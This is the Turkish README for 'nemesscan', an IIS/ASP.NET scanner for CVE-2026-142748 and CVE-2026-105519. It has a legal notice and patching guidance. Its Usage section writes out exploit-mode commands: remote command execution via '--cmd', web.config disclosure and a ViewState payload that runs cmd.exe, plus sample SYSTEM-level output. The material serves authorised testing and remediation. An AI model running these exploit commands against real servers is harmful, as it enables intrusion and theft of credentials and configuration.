# nemesscan

[English](README.md)

> **Kullanmadan önce yasal bildirimi okuyun.** nemesscan yalnızca önceden yazılı
> izin aldığınız sistemlerde kullanılabilir. Kullanımdan, gönderilen her
> komuttan ve doğacak her türlü zarardan sorumluluk tamamen kullanıcıya — aracı
> çalıştıran kişiye — aittir, yazara değil.

Microsoft IIS ve IIS üzerinde ASP.NET Framework arar. Varsayılan olarak yalnızca `GET /` gönderir ve istismar isteği göndermez.

`--poc enable` isteğe bağlı bir `CVE-2026-142748` kontrolü ekler. IIS ve ASP.NET Framework olarak görünen bir uçta o CVE'nin istek zincirini gönderir, hedefte `whoami` çalıştırır ve hesap adını geri okur. Bir konak yalnızca tam bir hesap adı döndüğünde `affected` olarak listelenir. `--cmd "<komut>"` eklerseniz `whoami` yerine o komut çalışır ve çıktısı konak başına yazdırılır. `--poc enable` verilmedikçe hiçbir şey gönderilmez. Bu bir istismar isteğidir: yalnızca sahibi olduğunuz veya yazılı izin aldığınız sistemlerde kullanın.

`CVE-2026-142748`, IIS ve ASP.NET Framework işaretleri birlikte görüldüğünde sayılır. `CVE-2026-105519`, Microsoft IIS kendisi tanındığında sayılır. Her iki sayım da exposure candidate kaydıdır, kesin bulgu değildir. Başlıklar 2026-12-08 .NET Framework güncellemesinin veya 2026-12-10 Windows güncellemesinin kurulu olup olmadığını göstermez. `X-AspNet-Version` CLR ailesidir, yama seviyesi değildir.

## Yasal bildirim

**Bu bildirim kullanım koşuludur.** nemesscan yazılımını indiren, kopyalayan, derleyen, çalıştıran veya dağıtan her gerçek ve tüzel kişi için bağlayıcıdır.

### 1. Yalnızca izinli sistemlerde kullanım zorunludur

nemesscan yalnızca, sistem sahibinden **önceden yazılı izin** aldığınız sistemlerde kullanılabilir. Yazılı izin; kapsamdaki sistemleri, adres aralıklarını ve portları, izin verilen test zaman aralığını ve izin verilen eylemleri — `--poc enable` istismar zincirinin gönderilmesine izin verilip verilmediği dahil — açıkça belirtmeli ve bu izni verme yetkisi olan kişi tarafından imzalanmalıdır.

Bir IP adresi izin değildir. Açık bir port, çalışan bir servis, bir ürün başlığı, bir DNS kaydı veya "herkese açık" görünen bir sunucu izin değildir. Bir kapsam için alınan izin başka bir kapsama yayılmaz. Olağan biçimler; imzalı sızma testi sözleşmesi, iş mektubu (engagement letter), test kuralları belgesi (rules of engagement) veya hedefi tam olarak kapsayan yayımlanmış bir bug bounty kapsamıdır.

Hedefi kapsayan bir belge gösteremiyorsanız izniniz yoktur.

### 2. Yasak kullanımlar

nemesscan'i asla şunlar için kullanmayın:

- izinli olmadığınız bir sisteme erişmek, yoklamak, taramak veya saldırmak;
- erişme yetkiniz olmayan veriyi okumak, kopyalamak, değiştirmek, silmek veya dışarı sızdırmak;
- herhangi bir sistemin hizmet kalitesini düşürmek, kesintiye uğratmak veya hizmet dışı bırakmak, üretim iş yükünü kesmek;
- sahipliğini doğrulamadan kendinize ait sandığınız bir sistemi test etmek — paylaşımlı barındırma, bulut hesapları, reseller alanları ve yönetilen hizmetler genellikle başkasına aittir;
- suç, intikam veya yıkım amacına hizmet etmek;
- kimliğinizi gizlemek, kaynak adresi taklit etmek veya izini kaybettirmek için trafiği üçüncü bir taraf üzerinden geçirmek.

### 3. `--poc enable` bir kontrol değil, istismardır

`--poc enable`, `CVE-2026-142748` için gerçek bir istismar zinciri gönderir; `--poc enable --cmd` ise hedefte isteğe bağlı bir komut çalıştırır. Hazırlıksız, güncellenmemiş veya üretim bir sistemde bu; uygulama havuzunu geri dönüştürebilir, hata kayıtları bırakabilir, EDR veya SOC alarmı tetikleyebilir ya da canlı bir saldırı olarak ele alınabilir. Yalnızca yazılı izniniz bu CVE'nin istismarına açıkça izin veriyorsa kullanın ve `--cmd` olmadan `--poc enable` tercih edin; sabit `whoami` kontrolü veri değiştirmeden kod yürütmeyi kanıtlar.

### 4. Sorumluluk tamamen kullanıcıya aittir

Kullanıcı (operatör), nemesscan'i çalıştıran gerçek veya tüzel kişidir. Aşağıdaki konularda sorumluluk münhasıran ve tamamen kullanıcıya aittir:

- izni almak, izni okumak ve kapsamı içinde kalmak;
- gönderilen her istek, çalıştırılan veya denenmiş her komut ve bunların sonucu;
- veri kaybı, bozulmuş durum, hizmet kesintisi, kesinti maliyeti, açığa çıkan bilgi ve üçüncü taraf talepleri dahil her türlü doğrudan veya dolaylı zarar;
- kullanıcının bulunduğu ülke ve hedefin bulunduğu ülke hukuku dahil tüm yürürlükteki mevzuata uyum;
- gizlilik, veri işleme koşulları ve sistem sahibine veya bir denetim otoritesine bildirim yükümlülükleri gibi sözleşmesel yükümlülüklere uyum;
- hedef çıktısını — hesap adları, komut çıktısı, konak bilgileri — yürürlükteki veri koruma hukukuna uygun olarak toplamak, saklamak, iletmek ve silmek.

Yazar ve telif hakkı sahibi kullanıcı değildir. Yazar hedefleri seçmez, kullanımı yönlendirmez, sonuçları almaz ve kullanıcının yazılımla ne yaptığı üzerinde denetim sahibi değildir. **nemesscan'in kullanımına ilişkin sorumluluk, yazan kişiye değil, kullanan kişiye aittir.**

Kullanıcı; bu yazılımı kullanmasından, yanlış kullanmasından veya dağıtmasından ya da bu bildirimi ihlal etmesinden doğan her türlü talep, dava, zarar ve masrafı — makul avukatlık ücretleri dahil — yazara ve telif hakkı sahibine karşı tazmin etmeyi ve sorumluluktan berî kılmayı kabul eder.

### 5. Garanti yoktur

nemesscan "olduğu gibi" sunulur; ticari elverişlilik, belirli bir amaca uygunluk, doğruluk ve ihlal etmeme dahil hiçbir açık veya örtük garanti verilmez.

Sonuçlar her iki yönde de yanlış olabilir. Yanıt başlıkları hangi güncellemelerin kurulu olduğunu kanıtlamaz; bu yüzden sayılan bir konak zaten yamalı olabilir. `--poc enable` çalışması zafiyetli bir konakta başarısız olabilir: iniş sayfası listesi o sürümü kapsamıyorsa, webroot `C:` sürücüsünde değilse, `targetFramework` 4.6.2 veya üstündeyse ya da bir filtre isteği engelliyorsa. Başarısız kontrol, konağın güvenli olduğunu kanıtlamaz. Bir güvenlik kararını, uyumluluk beyanını veya hukuki sonucu yalnızca bu araca dayandırmayın.

### 6. Sorumluluğun sınırlandırılması

Yürürlükteki hukukun izin verdiği azami ölçüde, yazar ve telif hakkı sahibi; bu yazılımın kullanımından, yanlış kullanımından, kullanılamamasından veya dağıtılmasından doğan doğrudan, dolaylı, arızi, özel, sonuçsal veya cezai nitelikli zararlardan, kâr kaybından, veri kaybından, iş kesintisinden, itibar zararından veya hukuki masraflardan, bu tür bir zarar olasılığı kendisine bildirilmiş olsa dahi sorumlu değildir.

Sorumluluğun hukuken bertaraf edilemediği hâllerde sorumluluk, kullanıcının bu yazılım için fiilen ödediği tutarla — ki bu sıfırdır — sınırlıdır.

### 7. Cezai ve hukuki riskler

Bir bilişim sistemine izinsiz erişim ve sistemde veya verilerde bozma, çoğu ülkenin hukukunda suçtur. Örnekler: ABD Bilgisayar Dolandırıcılığı ve Kötüye Kullanım Yasası (CFAA), Birleşik Krallık Computer Misuse Act 1990 ve Türkiye'de 5237 sayılı Türk Ceza Kanunu'nun 243 ve 244. maddeleri. Bunlara ek olarak hukuk davaları, ihtiyati tedbir, tazminat ve sözleşme cezaları gündeme gelebilir. "Sadece tarıyordum", "port açıktı" ve "kapsamı bilmiyordum" savunma değildir.

nemesscan bir sertifika, denetim görüşü veya hukuki değerlendirme değildir. Bir bulgunun bildirilmesi sorumluluğu yazara aktarmaz.

### 8. Kabul

nemesscan'i indirmek, kopyalamak, derlemek, çalıştırmak veya dağıtmak; bu bildirimi okuduğunuz, anladığınız ve bütünüyle kabul ettiğiniz anlamına gelir. Bildirimin herhangi bir bölümü sizin için kabul edilemezse veya kullanımınızın izinli olduğunu teyit edemiyorsanız yazılımı kullanmayın ve elinizdeki tüm kopyaları silin.

## Bulgular

| CVE | Ne zaman sayılır | Başlığın göstermediği güncelleme |
| --- | --- | --- |
| CVE-2026-142748 | Microsoft IIS ve ASP.NET Framework birlikte vardır | 2026-12-08 .NET Framework güvenlik güncellemesi |
| CVE-2026-105519 | Microsoft IIS tanınır; ASP.NET Framework şart değildir | 2026-12-10 Windows güvenlik güncellemesi |

`Microsoft-HTTPAPI` ve IIS’siz ASP.NET Core sayılmaz. Sayım bir exposure candidate kaydıdır. Tarayıcı bir konağı kesin onaylamaz. `--assume-confirmed` yalnızca test için exposure candidate kayıtlarını `confirmed` sayar; güncellemenin eksik olduğunu kanıtlamaz. `affected` ayrıdır: yalnızca tamamlanmış bir `--poc enable` kontrolüyle dolar.

## Bulguyu kapatma

Exposure candidate, ürünün görüldüğü anlamına gelir. Güvenlik güncellemesinin eksik olduğunu kanıtlamaz. Başlık kanıtı `confirmed` veya `affected` alanını doldurmaz: `confirmed` yalnızca `--assume-confirmed` ile, `affected` yalnızca tamamlanmış bir `--poc enable` kontrolüyle dolar. Emin olmak için o sunucunun güncelleme kaydına bakın. Tespit dosyası, kontrol edilecek sunucuların listesidir; `affected` satırı kod yürütmenin orada kanıtlandığını söyler, hangi güncellemenin eksik olduğunu söylemez.

İki güncelleme de kurulur. Biri diğerinin yerine geçmez.

1. CVE-2026-142748 için, ASP.NET Framework barındıran her sunucuya 2026-12-08 .NET Framework güvenlik güncellemesini kurun. Paket Windows sürümüne göre değişir. [Microsoft Security Update Guide](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2026-142748) kaydından seçin.
2. CVE-2026-105519 için, IIS tanınan her sunucuya 2026-12-10 Windows güvenlik güncellemesini kurun. Bu Windows güncellemesi .NET Framework güncellemesini içermez. Sürüme ait paket [CVE-2026-105519 Security Update Guide kaydındadır](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2026-105519).
3. Güncellemeler kurulduktan sonra sunucunun kendisini yeniden başlatın. Yalnızca IIS’i veya uygulama havuzunu yeniden başlatmak güncellemeyi tamamlamaz. İkisi de kurulduysa tek yeniden başlatma ikisini de kapsar.
4. O sunucuda paketlerin kurulu olduğunu ve yeniden başlatmanın bittiğini doğrulayın. Windows Update geçmişini, Microsoft’un yüklü .NET Framework güncellemelerini listeleme yönergesini veya Microsoft Defender Vulnerability Management aracını kullanın. `X-AspNet-Version` ve `Server` başlığı yama seviyesi değildir.

Önce internete açık IIS sunucularını ve hassas uygulama barındıran sunucuları kapatın. Microsoft’un dağıtım notları [CVE-2026-105519 müşteri rehberinde](https://www.microsoft.com/en-us/msrc/blog/2026/12/customer-guidance-for-the-out-of-band-iis-security-update-cve-2026-105519) ve [iki kayıt için Defender rehberinde](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/) vardır.

Bu iki kayıt, ilgili güncellemeler kuruluysa ve kurulumdan sonra yeniden başlatma tamamlandıysa kapanmıştır. Güncellemelerden biri yoksa veya sunucu kurulumdan sonra yeniden başlamadıysa açık kabul edin.

Klasik ASP.NET sunucusunun ele geçirilmiş olabileceğinden şüpheleniliyorsa, güncelleme çalınmış bir makine anahtarıyla kazanılmış erişimi kaldırmaz. Bu anahtarları değiştirmek için Microsoft’un yönergesini izleyin.

## Geliştirici

Cuma KURT <cumakurt@gmail.com>

- https://github.com/cumakurt/nemesscan
- https://www.linkedin.com/in/cuma-kurt-34414917/

## Lisans

Copyright (C) 2026 Cuma KURT

nemesscan, GNU Affero Genel Kamu Lisansı sürüm 3 veya daha sonraki bir sürüm ile özgür yazılımdır. Tam metin [LICENSE](LICENSE) dosyasındadır.

Lisans yalnızca bu yazılıma ilişkin hakları verir. Hiçbir sistemi test etme izni vermez ve yukarıdaki yasal bildirimde anlatılan iznin yerine geçmez. Bir sistemi test etme izni o sistemin sahibinden alınmalıdır ve bu lisanstan ayrıdır.

## Kurulum

Go 1.22 veya daha yenisi gerekir. `make install` bu dizinde `./nemesscan` dosyasını derler. İkiliyi başka bir yere kopyalamaz.

1. Go’yu kurun ve sürümü kontrol edin:

```sh
go version
```

Debian veya Kali üzerinde:

```sh
sudo apt install golang-go
```

Dağıtım paketi Go 1.22 veya daha yeni olmalıdır. Daha eskiyse resmi araç zincirini [go.dev/dl](https://go.dev/dl/) adresinden kurun.

2. `Makefile` dosyasının bulunduğu proje dizinine girin:

```sh
cd /path/to/nemes
```

3. İkiliyi bu dizinde derleyin:

```sh
make install
```

4. Programın açıldığını kontrol edin:

```sh
./nemesscan --help
```

Programı bu dizinden `./nemesscan` olarak çalıştırın veya dizini `PATH` değişkenine ekleyin.

## Kullanım

### Temel tarama

```sh
# Tek host (varsayılan portlar: 80,443,8080)
./nemesscan --target 192.0.2.10

# CIDR aralığı
./nemesscan --target 192.0.2.0/24

# Hostname / URL (URL kendi portunu korur, Host/SNI gönderilir)
./nemesscan --target www.example.com
./nemesscan --target https://www.example.com/app

# Dosyadan hedef + özel port/aralık
./nemesscan -f targets.txt --port 80,443,8080,8443,8000-8010

# JSON / JSONL çıktı
./nemesscan --target 192.0.2.10 --json
./nemesscan --target 192.0.2.10 --jsonl
```

### PoC doğrulaması (yalnızca yetkili test)

```sh
# Tüm yerleşik PoC'leri otomatik çalıştır (CVE-2026-142748 + CVE-2026-105519)
./nemesscan --target 192.0.2.10 --poc enable

# Yalnızca CVE-2026-105519 disclosure probe
./nemesscan --target 192.0.2.10 --poc 105519

# Yalnızca CVE-2026-142748 RCE doğrulaması
./nemesscan --target 192.0.2.10 --poc 142748

# İkisini açıkça seç
./nemesscan --target 192.0.2.10 --poc 142748,105519
```

### CVE-2026-105519 (IIS path-equivalence kaynak ifşası)

```sh
# Varsayılan otomatik probe (web.config ifşası dener)
./nemesscan --target https://iis.example --poc 105519

# Belirli bir korumalı dosyayı probe et
./nemesscan --target https://iis.example --poc 105519 --poc-105519-file web.config

# Birden fazla dosya dene (ilk doğrulanan/preflight geçen sonuçta durur)
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-file connectionstrings.config

# Beklenen SHA-256 ile kesin doğrulama (upstream tarzı kanıt)
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-sha256 <web.config-icin-64-hex-sha256>

# Güvenli ViewState preflight (gadget payload gönderilmez)
# web.config ifşa olduysa ve literal machineKey varsa, yakalanan __VIEWSTATE
# değerinin legacy SHA1 MAC preflight'ını geçip geçmediğini kontrol eder.
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-viewstate-page /viewstate.aspx

# Açık RCE payload gönderimi (yalnızca yetkili test, yürütme teyidi gerekir)
# Preflight geçmiş olmalı; komutun gözlemlenebilir bir yan etkisi olmalıdır.
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-viewstate-page /viewstate.aspx \
  --poc-105519-rce \
  --poc-105519-exe "C:\\Windows\\System32\\cmd.exe" \
  --poc-105519-args "/c whoami > C:\\Windows\\Temp\\cve-2026-105519-marker.txt"
```

### CVE-2026-142748 (ASP.NET Framework RCE zinciri)

```sh
# Sabit whoami doğrulaması (varsayılan)
./nemesscan --target 192.0.2.10 --poc 142748

# Özel komut çalıştır ve stdout/stderr yazdır
./nemesscan --target 192.0.2.10 --poc 142748 --cmd "whoami /all"

# Varsayılan olmayan hedefler için landing/base-path/traversal ayarı
./nemesscan --target https://app.example --poc 142748 \
  --base-path /owa/auth \
  --dots 12 \
  --max-segment 260 \
  --read-retries 5

# Özel WinSxS landing listesi kullan
./nemesscan --target 192.0.2.10 --poc 142748 --winsxs-file ./winsxs.txt
```

### Operasyonel örnekler

```sh
# PoC audit kaydı (JSONL, secret key materyali içermez)
./nemesscan --target 192.0.2.0/24 --poc all --audit-log ./poc-audit.jsonl

# Resume güvenli tarama (varsayılan). Önceki ilerlemeyi silmek için --fresh.
./nemesscan --file targets.txt --poc all
./nemesscan --file targets.txt --poc all --fresh

# Test/lab assumption modu (yalnızca header; yamanın eksik olduğunun kanıtı değil)
./nemesscan --target 192.0.2.10 --assume-confirmed
```

Hedef bir IP adresi, CIDR öneki, ana makine adı veya `http://` / `https://` URL'sidir. Dosyada satır başına bir hedef yazılır. Boş satırlar ve `#` ile başlayan satırlar yok sayılır.

- **IP adresi veya CIDR öneki**: varsayılan portları (veya `--port` listesini) tarar.
- **Ana makine adı**, örnek `www.example.com`: DNS ile çözülür, dönen her adres varsayılan portlarda (veya `--port` listesinde) taranır. Ana makine adı `Host` başlığında ve TLS SNI'de gönderilir.
- **`http://host` veya `https://host` URL'si**: DNS ile çözülür ve yalnızca o portu tarar — `http://` için `80`, `https://` için `443` veya URL'de açıkça yazılan port (`https://host:8443`). `--port` bu hedefe port eklemez. Yol ve sorgu yok sayılır. Ana makine adı `Host` başlığında ve TLS SNI'de gönderilir.
- **Şemasız `host:port`**: çözülen adreste yalnızca o portu tarar.

Çözülemeyen ana makine adı hatadır.

IPv4 önekleri bellekte tek tek açılmaz. Adresler taranırken sırayla dolaşılır. Önekteki her adres, ağ ve yayın adresleri dahil, taranır. `0.0.0.0/0` tüm IPv4 adres alanını kapsadığı için reddedilir. IPv6 öneki bellekte açılır ve 65536 adresle sınırlıdır.

## Durdurulan taramaya devam etme

Tarama çalışırken ilerlemesini geçerli dizindeki `.nemesscan-state-<id>.json` dosyasına kaydeder. `id`, hedeflerin, portların ve sonucu değiştiren seçeneklerin — `--assume-confirmed`, `--poc`, `--cmd`, `--base-path`, `--dots`, `--max-segment` ve iniş listesi — kısa bir hash'idir. Zaman aşımları ve `--concurrency` bu kimliğe girmez; değiştirmeleri ilerlemeyi kaybettirmez.

Tarama Ctrl+C ile durdurulur, sonlandırılır veya çökerse aynı komutu yeniden çalıştırın. Stderr'e aşağıdaki gibi bir satır yazdırır ve devam eder:

```text
resuming: 5/6 jobs already done
```

Biten uçlar atlanır, kalanlar taranır. Durdurmadan önceki tespitler, sayımlar ve `affected` sonuçları korunur ve nihai rapor ile dosyalara dahil edilir. Durdurma yine 130 ile çıkar ve durum dosyası sonraki koşu için saklanır.

Kaydedilmiş dosya bozuk veya başka bir sürümden ise tarayıcı uyarı yazdırır ve dosyayı kullanmak yerine baştan başlar.

Tarama bitince durum dosyası silinir ve sonraki koşu baştan başlar. `--fresh` kaydedilmiş durumu silip her an sıfırdan başlar; terk edilmiş bir taramadan kalan durum dosyasını da siler, böylece sonraki koşu ona devam etmez. Farklı hedef veya sonucu değiştiren seçeneklerle yapılan tarama farklı durum dosyası kullanır ve kendi taramasına başlar; eski yarım kalmış durum dosyaları otomatik silinmez, artık gerekmediğinde `.nemesscan-state-*.json` dosyalarını silin. Aynı argümanlarla iki taramayı eşzamanlı çalıştırmayın: ikisi aynı durum dosyasına yazar.

Durum dosyası hedef adresleri, hesap adları ve komut çıktısı içerebilir ve yalnızca sahibinin erişebileceği izinlerle oluşturulur. Tarama terk edilirse ve veriler diskte kalmamalıysa dosyayı silin.

## Seçenekler

| Seçenek | Anlamı |
| --- | --- |
| `--target`, `-t` | IP adresi, CIDR öneki, ana makine adı veya http(s) URL'si. Birden fazla kez verilebilir. |
| `--file`, `-f` | Hedef dosyası. |
| `--port` | IP, CIDR ve şemasız ana makine adı hedefleri için port veya aralık. Varsayılan `80,443,8080`. Listeyi değiştirir. En fazla 128 port. URL veya `host:port` hedefi kendi portunu korur. |
| `--connect-timeout` | TCP zaman aşımı. Varsayılan `2s` (100ms–30s). |
| `--timeout` | Parmak izi ve PoC istekleri için HTTP zaman aşımı. Varsayılan `5s` (100ms–60s). |
| `--concurrency` | Bağlantı havuzu ve parmak izi havuzu için işçi sayısı. Varsayılan 256, en fazla 512. |
| `--json` | Makinece okunur raporu standart çıktıya yazar. |
| `--jsonl` | Her sonuç için tek satırlık JSON (JSONL) yazar. |
| `--open-only` | Uyumluluk için durur. Metin rapor zaten port satırı basmaz. |
| `--assume-confirmed` | Her exposure candidate kaydını `confirmed` sayar. Yalnızca test ve laboratuvar koşuları içindir; başlıklar güncellemenin eksik olduğunu kanıtlamaz. |
| `--fresh` | Kaydedilmiş ilerlemeyi yok sayıp siler ve taramaya baştan başlar. |
| `--poc` | PoC seçimi: `enable`/`all` (tüm yerleşik kontroller), `none` veya virgüllü liste (`142748`, `105519`). Varsayılan kapalıdır. |
| `--cmd` | CVE-2026-142748 için `whoami` yerine çalıştırılacak komut. `--poc enable`/`142748`/`all` gerektirir. Standart çıktı ve hata çıktısı konak başına yazdırılır. |
| `--winsxs` | WinSxS iniş dizini adı veya sayfa yolu, birden fazla kez verilebilir. Gömülü listeyi değiştirir. |
| `--winsxs-file` | İniş adaylarını gömülü liste yerine bu dosyadan okur. |
| `--base-path` | Uygulama sanal dizini, örnek `/owa/auth`. Varsayılan `/`. |
| `--dots` | `...` dolaşma segmenti sayısı. Varsayılan 8; derin webroot için artırın. |
| `--max-segment` | http.sys `UrlSegmentMaxLength`. Varsayılan 260; yalnızca hedef bu kayıt değerini değiştirdiyse artırın. |
| `--read-retries` | İniş sayfası başına geri okuma denemesi. Varsayılan 3 (1–10). |
| `--poc-105519-file` | CVE-2026-105519 için probe edilecek korumalı dosya (tekrarlanabilir). Varsayılan: `web.config`. |
| `--poc-105519-sha256` | Kesin CVE-2026-105519 doğrulaması için beklenen dosya SHA-256 değeri. |
| `--poc-105519-viewstate-page` | Güvenli legacy ViewState MAC preflight için ASP.NET sayfa yolu (gadget payload göndermez). |
| `--poc-105519-rce` | Açık mod: preflight geçerse imzalı ViewState payload’u POST eder. `--poc-105519-viewstate-page` ve `--poc-105519-exe` gerektirir; yürütme yan etki ile doğrulanmalıdır. |
| `--poc-105519-exe` | `--poc-105519-rce` için çalıştırılacak dosya (yalnızca yetkili test). |
| `--poc-105519-args` | `--poc-105519-rce` için argümanlar. |
| `--audit-log` | PoC eylemleri için JSONL audit kayıtlarını bu dosyaya ekler. |

443 ve 8443 önce HTTPS dener. Diğer portlarda önce HTTP, sonra HTTPS denenir. Yönlendirmeler izlenmez. Varsayılan olarak yalnızca `GET /` gönderilir; `--poc enable` aşağıda anlatılan iki doğrulama isteğini ekler. Bağlantılar doğrudan kurulur. Hedefler sıklıkla IP adresi veya kendinden imzalı sunucu olduğu için TLS sertifikası doğrulanmaz; ana makine adı hedeflerinde ad yine SNI ve `Host` başlığı için gönderilir.

### PoC kontrolü ve komut çalıştırma

`--poc enable` varsayılan olarak kapalıdır ve yalnızca parmak izi Microsoft IIS ile ASP.NET Framework olarak tanımlanan uçlarda çalışır. Yalnızca IIS olan uç, ASP.NET Core ve HTTP yanıtı vermeyen konak atlanır; JSON kaydında `poc` değeri bulunmaz.

Bir koşu iki istektir: ilki hedefte `cmd` başlatır, ikincisi çıktıyı geri okur. `--cmd` verilmezse komut `whoami` olur. `--cmd` verilirse verdiğiniz komut çalışır. Taramayı çalıştıran makinede hiçbir şey çalıştırılmaz. İki istek de istek başına zaman aşımı olarak `--timeout` değerini kullanır.

`--cmd` verilmediğinde bir konak yalnızca geri okunan yanıt komutun eklediği işaretle bitiyorsa ve önündeki metin tek bir Windows hesap adıysa `affected` sayılır. Kesilmiş geçici dosya, hata sayfası, yansıtılan payload veya erişim reddedildi iletisi kabul edilmez. `--cmd` verildiğinde geri okuma tamamlandığında konak `affected` sayılır, çünkü komut sonuna kadar çalışmıştır.

Tespit dosyası başarısızlık durumunda yalnızca `poc: failed` kaydını içerir.

`--cmd` konak başına bir blok yazdırır, böylece sonuç terminalde de okunur:

```text
== 192.0.2.10:80  cmd: whoami /all
nt authority\system
--- stderr ---
```

#### .NET sürüm kapsamı

Zincir, VB olarak derlenen var olan bir ASP.NET sayfasına ihtiyaç duyar. Güvenilir tek iniş noktası `C:\Windows\WinSxS` içindeki DCS sıkıştırmalı `aspnet_webadmin\default.aspx` sayfasıdır. Dizin adının sonundaki içerik hash'i çevrimdışı türetilemez ve her .NET Framework sürümünün kendi dizini vardır. Bu yüzden tarayıcı bir aday listesini dolaşır ve derlenen ilk sayfada durur.

Gömülü listede 51 kayıt vardır: Windows 7–11 ve Windows Server 2008 R2–2025 üzerinde .NET Framework 2.0–4.8.1, ARM64 dahil. Normalde bu listeye dokunmanız gerekmez. Üç durumda değişiklik gerekir:

- **Sürüm listede yok.** Adı hedeften `dir C:\Windows\WinSxS\*aspnet_webadmin* /b` ile alıp `--winsxs` ile verin veya bir dosyaya yazıp `--winsxs-file` ile geçin.
- **Webroot çok derinde.** `--dots` değerini artırın; her `...` bir dizin seviyesi yukarı çıkar.
- **Hedef `UrlSegmentMaxLength` değerini yükseltmiş.** `--max-segment` değerini eşleştirin.

Var olan bir dizin otomatik olarak kullanılabilir değildir: sıkıştırılmamış C# sayfası VB olarak derlenmez ve 500 üretir. Kullanılabilir sayfa `DCS\x01` ile başlar; `--winsxs-file` kayıtları sırayla denendiği için doğrulanmış olanları başa koyun.

Tüm adaylar 404 dönerse dolaşma iniş yapmamıştır: webroot'un `C:` sürücüsünde olduğunu ve .NET Framework sürümünün listedeki bir kayıtla eşleştiğini kontrol edin. Tüm adaylarda 400 görülmesi genellikle `targetFramework >= 4.6.2` anlamına gelir; orada `...` artık `..` sayılmaz ve zafiyet uygulanmaz.

Dolaşılarak taranan bir önekte eşleşen her uç kontrolü alır; büyük bir aralık çok sayıda istismar isteği demektir. Yalnızca birkaç konağı kontrol etmeniz gerekiyorsa `--target` ile tek tek hedef verin.

Başarısız kontrol çıkış kodunu değiştirmez; biten tarama yine 0 ile çıkar.

## Çıktı

Terminalde özet ve ilerleme aynı satırda güncellenir. Satır aşağı akmaz.

Normal bitişte satırda listelenen adresler yalnızca `confirmed` kayıtlardır. Bu tarayıcı başlıklardan kesin onay üretmez, bu yüzden `--assume-confirmed` verilmedikçe o liste boş kalır. Bu anahtar verildiğinde her exposure candidate `confirmed (assumed)` olarak listelenir.

`affected` alanı ve listesi yalnızca `--poc enable` ile vardır. Verilmediğinde ne satırda ne JSON raporunda `affected` değeri bulunur. Verildiğinde bir konak yalnızca doğrulama tam bir hesap adı döndürdüğünde `192.0.2.10:80 affected whoami=<hesap>` olarak görünür; başarısız kontrol `affected` listesine girmez. Doğrulanan konaklar `confirmed` kayıtlarından önce yazılır ve `--assume-confirmed` onları değiştirmez:

```text
nemesscan  ... confirmed 1  affected 1  192.0.2.10:80 affected whoami=nt authority\system  192.0.2.10:80 confirmed (assumed)
```

Satırda `CVE-2026-142748` ve `CVE-2026-105519` sayıları ayrı görünür.

Bir exposure candidate bulunursa IP, port, CVE kimlikleri ve yanıt ayrıntıları `nemesscan-detected-YYYYMMDD-HHMMSS-<pid>.txt` dosyasına yazılır. Mutlak yol, durum satırının altındaki satırda yazılır. Dosya adındaki damga yerel zamandır ve dosya başlığında da tekrarlanır. Bu satırlar kesin bulgu değildir. `--assume-confirmed` verildiğinde satırlar `confirmed (assumed)` olarak işaretlenir ve dosya başlığı bunun bu anahtardan gelen bir varsayım olduğunu söyler. Otomatik metin raporları PoC için yalnızca durum bilgisini saklar. Hesap adları, komutlar, komut çıktıları ve PoC hata ayrıntıları bu dosyalara yazılmaz.

Unix sistemlerinde program yeni rapor dosyalarını yalnızca dosya sahibinin okuyup yazabileceği izinlerle oluşturur (`0600`). Aynı adlı dosya varsa işlem hata verir ve mevcut dosya korunur. Bu koruma eski raporları veya yönlendirilen standart çıktıyı kapsamaz. Terminal ve JSON çıktıları hassas veri içerebilir. İptal durumunda özet satırında hesap adları gösterilmez.

Program metin raporunu önce aynı dizindeki geçici bir dosyaya yazar. Yazma ve kapatma başarılı olursa dosyaya son adını sabit bağlantı (hard link) ile verir. Dosya sistemi sabit bağlantıyı desteklemiyorsa program hata bildirir. Program zorla sonlandırılırsa dizinde `.nemesscan-*.tmp` dosyası kalabilir.

Ctrl+C taramayı durdurur. O ana kadar bulunan exposure candidate kayıtları saklanır. Her adres `exposure_candidate` ve eşleşen CVE kimlikleriyle yazılır; örnek: `CVE-2026-142748,CVE-2026-105519`.

- 10 veya daha az kayıt aynı satırda yazılır.
- 10’dan fazla kayıt `nemesscan-detected-*.txt` dosyasına yazılır ve yol alt satırda yazılır.

Bu dosya onaylanmış zafiyet listesi değildir. `--poc enable` ile 10’dan fazla konak doğrulanırsa, o liste `nemesscan-affected-*.txt` dosyasına hesap adları çıkarılarak yazılır. O dosya yalnızca biten tarama için yazılır; Ctrl+C ile durdurulan tarama tespit listesini saklar.

JSON raporunda `cancelled` alanı Ctrl+C veya SIGTERM ile durdurulan işlemlerde `true`, normal tamamlanmada `false` olur. `full_results` alanı hangi kayıtların saklandığını belirtir. Tamamlanmayı kontrol ederken `cancelled` alanıyla birlikte çıkış koduna bakın.

`--json` küçük taramalarda her port kaydını içerir. Yürüyerek taranan bir önekte JSON, sayıları ve exposure candidate kayıtlarını tutar; kapanmış her portu tutmaz.

Koşu kaydedilmiş ilerlemeden devam ettiyse `resumed` doğrudur. `--poc enable` ile JSON raporuna üst düzeyde `poc` ve `exploit_probe`, `--cmd` kullanıldıysa `poc_command`, en az bir konak etkilendiğinde `counts.affected`, her kayıt için de `verified`, `executed` veya `failed` değerini taşıyan `poc` eklenir. Etkilenen kayıt ayrıca `affected: true`, `poc_command` ve standart çıktıyı taşıyan `poc_output` içerir; komut hata çıktısı yazdıysa `poc_stderr` görünür. Hiçbir konak etkilenmediğinde `affected` boş değil, hiç yazılmaz. `exploit_probe`, tarayıcıdan en az bir kontrol isteği çıktığında doğrudur.

Renk yalnızca terminalde kullanılır. `NO_COLOR` tanımlıysa veya `TERM=dumb` ise çıktı düz metindir.

## Çıkış kodları

| Kod | Anlamı |
| --- | --- |
| 0 | Tarama bitti veya yardım istendi. |
| 1 | Çalışma, dosya veya çıktı hatası. Çıktı hatası iptal koduna göre önceliklidir. |
| 2 | Hatalı komut satırı. |
| 130 | Tarama Ctrl+C veya SIGTERM ile durdu. |
